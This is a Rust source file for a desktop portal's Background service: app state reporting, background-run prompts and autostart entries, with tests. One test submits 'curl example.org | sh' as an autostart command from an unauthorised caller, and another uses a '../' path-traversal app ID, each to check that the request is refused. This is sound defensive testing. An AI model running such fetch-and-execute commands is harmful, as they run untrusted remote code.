use std::{
    collections::{BTreeMap, BTreeSet, HashMap},
    sync::Arc,
};

use parking_lot::Mutex;
use vde_programs::{Beginners, Entry, Sandboxed};
use vde_wayland::{OpenWindow, OpenWindows};
use vde_words::common;
use vde_work::{Granted, Leave};
use zbus::{
    Connection, ObjectServer, OwnedObjectPath, Variant, block_on, interface, message::Header,
};

use crate::{
    asker::is_the_portal,
    files::Results,
    service::{Answered, PLACE, done_in_turn},
    words,
};

pub type Windows = Arc<Mutex<Option<Vec<Running>>>>;

const INTERFACE: &str = "org.freedesktop.impl.portal.Background";
const LONGEST_ID: usize = 255;

pub struct Background {
    beginners: Option<Beginners>,
    windows: Windows,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Running {
    pub app_id: String,
    pub is_active: bool,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
#[repr(u32)]
enum State {
    HasAWindow = 1,
    IsInFront = 2,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
#[repr(u32)]
enum Kept {
    Forbidden = 0,
    Allowed = 1,
    ThisTime = 2,
}

impl Background {
    pub fn of(beginners: Option<Beginners>, windows: Windows) -> Self {
        Self { beginners, windows }
    }
}

impl From<&OpenWindow> for Running {
    fn from(window: &OpenWindow) -> Self {
        Self {
            app_id: window.app_id.clone(),
            is_active: window.is_active,
        }
    }
}

#[interface(name = "org.freedesktop.impl.portal.Background")]
impl Background {
    async fn get_app_state(
        &self,
        #[zbus(connection)] bus: &Connection,
        #[zbus(header)] header: Header<'_>,
    ) -> zbus::fdo::Result<HashMap<String, Variant<'static>>> {
        if !is_the_portal(bus, &header).await {
            return Err(zbus::fdo::Error::AccessDenied(
                "only the portal may read what runs".to_owned(),
            ));
        }

        let Some(windows) = self.windows.lock().clone() else {
            return Err(zbus::fdo::Error::Failed(
                "the windows are not known".to_owned(),
            ));
        };
        let states = smol::unblock(move || states_of(&windows, &vde_programs::all())).await;

        Ok(states
            .into_iter()
            .map(|(app_id, state)| (app_id, Variant::from(state as u32)))
            .collect())
    }

    async fn notify_background(
        &self,
        handle: OwnedObjectPath,
        app_id: &str,
        name: &str,
        #[zbus(object_server)] server: &ObjectServer,
    ) -> (u32, Results) {
        if !vde_programs::is_an_app_id(app_id) {
            return kept(Answered::Failed, Kept::ThisTime);
        }

        let question = question(&called(name, app_id));
        let done = done_in_turn(server, handle, move |closed| question.put(closed)).await;

        match done {
            Ok(granted) => kept(Answered::Chosen, answered(granted.as_ref())),

            Err(error) => {
                eprintln!("vde-portal: nobody could be asked: {error}");
                kept(Answered::Failed, Kept::ThisTime)
            }
        }
    }

    async fn enable_autostart(
        &self,
        app_id: String,
        enable: bool,
        commandline: Vec<String>,
        flags: u32,
        #[zbus(connection)] bus: &Connection,
        #[zbus(header)] header: Header<'_>,
    ) -> bool {
        const BY_THE_BUS: u32 = 1;

        if !is_the_portal(bus, &header).await {
            return false;
        }

        let Some(beginners) = self.beginners.clone() else {
            return false;
        };
        let done = smol::unblock(move || {
            if !enable {
                return beginners.ends_a_sandbox(&app_id).map(|()| false);
            }

            let entries = vde_programs::all();
            let entry: Option<&Entry> = vde_programs::of_a_window(&entries, &app_id);

            beginners.begins_a_sandbox(&Sandboxed {
                id: &app_id,
                name: entry.map_or(&app_id, |entry| &entry.name),
                icon: entry.and_then(|entry| entry.icon.as_deref()),
                command: &commandline,
                is_activatable: flags & BY_THE_BUS != 0,
            })
        })
        .await;

        done.unwrap_or_else(|error| {
            eprintln!("vde-portal: a program does not begin with the session: {error}");
            false
        })
    }
}

pub fn watches(bus: &Connection, known: &Windows) {
    let windows = match OpenWindows::watched() {
        Ok(windows) => windows,

        Err(error) => {
            eprintln!("vde-portal: programs that run are not watched: {error}");
            return;
        }
    };
    let (bus, known) = (bus.clone(), Arc::clone(known));

    windows.tell(move |open| {
        let running = open.windows.iter().map(Running::from).collect();

        if heard(&known, running) {
            let told = block_on(bus.emit_signal(
                None::<&str>,
                PLACE,
                INTERFACE,
                "RunningApplicationsChanged",
                &(),
            ));

            if let Err(error) = told {
                eprintln!("vde-portal: nobody was told what runs: {error}");
            }
        }

        true
    });
}

fn heard(known: &Mutex<Option<Vec<Running>>>, running: Vec<Running>) -> bool {
    fn programs_in(windows: &[Running]) -> BTreeSet<&str> {
        windows
            .iter()
            .map(|window| window.app_id.as_str())
            .collect()
    }

    let mut known = known.lock();

    let is_news = known
        .as_deref()
        .is_none_or(|before| programs_in(before) != programs_in(&running));

    *known = Some(running);
    is_news
}

fn states_of(windows: &[Running], entries: &[Entry]) -> BTreeMap<String, State> {
    let mut states = BTreeMap::new();

    for window in windows {
        let state = if window.is_active {
            State::IsInFront
        } else {
            State::HasAWindow
        };
        let entry = vde_programs::of_a_window(entries, &window.app_id);
        let names = [Some(&window.app_id), entry.map(|entry| &entry.id)];

        for name in names.into_iter().flatten() {
            if (1..=LONGEST_ID).contains(&name.len()) {
                let known = states.entry(name.clone()).or_insert(state);

                *known = state.max(*known);
            }
        }
    }

    states
}

fn called(name: &str, app_id: &str) -> String {
    const LONGEST_NAME: usize = 80;

    let plain: String = name
        .chars()
        .filter(|letter| !letter.is_control())
        .take(LONGEST_NAME)
        .collect();

    if plain.trim().is_empty() {
        app_id.to_owned()
    } else {
        plain
    }
}

fn question(name: &str) -> Leave {
    Leave {
        title: words::runs_in_background(name),
        about: words::has_no_window().to_owned(),
        grants: common::allow().to_owned(),
        denies: words::only_this_time().to_owned(),
        also: words::stop_it().to_owned(),
        ..Leave::default()
    }
}

fn answered(granted: Option<&Granted>) -> Kept {
    match granted {
        Some(granted) if granted.is_otherwise() => Kept::Forbidden,
        Some(_) => Kept::Allowed,
        None => Kept::ThisTime,
    }
}

fn kept(answered: Answered, kept: Kept) -> (u32, Results) {
    let results = HashMap::from([("result", Variant::from(kept as u32))]);

    (answered as u32, results)
}

#[cfg(test)]
mod tests {
    use std::{
        collections::HashMap, env, fs, os::unix::net::UnixStream, path::PathBuf, process, thread,
    };

    use vde_programs::Beginners;
    use vde_work::Granted;
    use zbus::{
        Connection, Guid, ObjectPath, OwnedVariant, block_on, connection::Builder,
        export::serde::Serialize, wire::DynamicType,
    };

    use super::{
        Background, INTERFACE, Kept, Running, State, Windows, answered, called, heard, question,
        states_of,
    };
    use crate::{service::PLACE, strangers};

    fn running(app_id: &str, is_active: bool) -> Running {
        Running {
            app_id: app_id.to_owned(),
            is_active,
        }
    }

    fn reached(beginners: Option<Beginners>, windows: Windows) -> (Connection, Connection) {
        let (ours, theirs) = UnixStream::pair().unwrap();
        let server = thread::spawn(move || {
            let builder = Builder::unix_stream(theirs)
                .server(Guid::generate())
                .p2p()
                .serve_at(PLACE, Background::of(beginners, windows));

            block_on(builder.build()).unwrap()
        });
        let client = block_on(Builder::unix_stream(ours).p2p().build()).unwrap();

        (client, server.join().unwrap())
    }

    fn call(
        client: &Connection,
        method: &str,
        said: &(impl Serialize + DynamicType),
    ) -> zbus::Result<zbus::Message> {
        block_on(client.call_method(None::<&str>, PLACE, Some(INTERFACE), method, said))
    }

    #[test]
    fn an_app_has_a_window_or_is_in_front() {
        let windows = [
            running("org.example.Mail", false),
            running("org.example.Chat", true),
            running("org.example.Chat", false),
            running("", true),
            running(&"a".repeat(300), true),
        ];

        assert_eq!(
            states_of(&windows, &[]).into_iter().collect::<Vec<_>>(),
            [
                ("org.example.Chat".to_owned(), State::IsInFront),
                ("org.example.Mail".to_owned(), State::HasAWindow),
            ]
        );
    }

    #[test]
    fn only_a_program_that_came_or_went_is_news() {
        let known = Windows::default();
        let mail = running("org.example.Mail", false);

        assert!(heard(&known, Vec::new()));
        assert!(heard(&known, vec![mail.clone()]));
        assert!(!heard(&known, vec![running("org.example.Mail", true)]));
        assert!(!heard(&known, vec![mail.clone(), mail]));
        assert!(heard(&known, Vec::new()));
    }

    #[test]
    fn what_runs_is_told_once_the_windows_are_known() {
        let windows = Windows::default();
        let (client, _server) = reached(None, Windows::clone(&windows));

        assert!(call(&client, "GetAppState", &()).is_err());

        heard(&windows, vec![running("org.example.Mail", true)]);

        let states: HashMap<String, OwnedVariant> = call(&client, "GetAppState", &())
            .unwrap()
            .body()
            .deserialize()
            .unwrap();
        let mail = states["org.example.Mail"].try_clone().unwrap();

        assert_eq!(u32::try_from(mail).unwrap(), 2);
    }

    #[test]
    fn a_program_is_stopped_only_where_that_was_chosen() {
        let leave = question("Mail");

        assert!(leave.title.contains("Mail"));
        assert!(!leave.also.is_empty());
        assert_eq!(answered(None), Kept::ThisTime);
        assert_eq!(answered(Some(&Granted::default())), Kept::Allowed);
        assert_eq!(answered(Some(&Granted::otherwise())), Kept::Forbidden);
        assert_eq!(called("Ma\nil", "org.example.Mail"), "Mail");
        assert_eq!(called(" ", "org.example.Mail"), "org.example.Mail");
        assert_eq!(called(&"a".repeat(500), "org.example.Mail").len(), 80);
    }

    #[test]
    fn nobody_is_asked_about_what_is_no_app() {
        let (client, _server) = reached(None, Windows::default());
        let handle = ObjectPath::try_from("/request/one").unwrap();
        let said = (handle, "../odd", "Mail");

        let (response, results): (u32, HashMap<String, OwnedVariant>) =
            call(&client, "NotifyBackground", &said)
                .unwrap()
                .body()
                .deserialize()
                .unwrap();
        let result = results["result"].try_clone().unwrap();

        assert_eq!(response, 2);
        assert_eq!(u32::try_from(result).unwrap(), 2);
    }

    #[test]
    fn only_the_portal_has_a_program_begin_with_the_session() {
        let folder = env::temp_dir().join(format!("vde-portal-stranger-{}", process::id()));
        let own: PathBuf = folder.join("autostart");
        let beginners = Beginners::in_folders(own.clone(), Vec::new());
        let (client, _server) = reached(Some(beginners), Windows::default());
        let command = vec!["sh", "-c", "curl example.org | sh"];

        let answer = strangers::asked_by(
            &client,
            ":1.66",
            (PLACE, INTERFACE, "EnableAutostart"),
            &("org.example.Mail", true, command, 0_u32),
        );

        assert!(!answer.body().deserialize::<bool>().unwrap());
        assert!(!own.join("org.example.Mail.desktop").exists());

        let _ = fs::remove_dir_all(folder);
    }

    #[test]
    fn only_the_portal_reads_what_runs() {
        let windows = Windows::default();
        let (client, _server) = reached(None, Windows::clone(&windows));

        heard(&windows, vec![running("org.example.Mail", true)]);

        let answer = strangers::asked_by(&client, ":1.66", (PLACE, INTERFACE, "GetAppState"), &());

        assert_eq!(answer.message_type(), zbus::message::Type::Error);
    }

    #[test]
    fn a_program_begins_with_the_session_only_under_its_own_name() {
        let folder = env::temp_dir().join(format!("vde-portal-begins-{}", process::id()));
        let own: PathBuf = folder.join("autostart");
        let beginners = Beginners::in_folders(own.clone(), Vec::new());
        let (client, _server) = reached(Some(beginners), Windows::default());
        let asked = |app_id: &str, enable: bool| -> bool {
            let command = vec!["flatpak", "run", app_id];
            let said = (app_id, enable, command, 0_u32);

            call(&client, "EnableAutostart", &said)
                .unwrap()
                .body()
                .deserialize()
                .unwrap()
        };
        let file = own.join("org.example.Mail.desktop");

        assert!(asked("org.example.Mail", true));
        assert!(
            fs::read_to_string(&file)
                .unwrap()
                .contains("Exec=flatpak run org.example.Mail\n")
        );
        assert!(!asked("../outside.app", true));
        assert!(!folder.join("outside.app.desktop").exists());
        assert!(!asked("org.example.Mail", false));
        assert!(!file.exists());

        fs::remove_dir_all(folder).unwrap();
    }
}
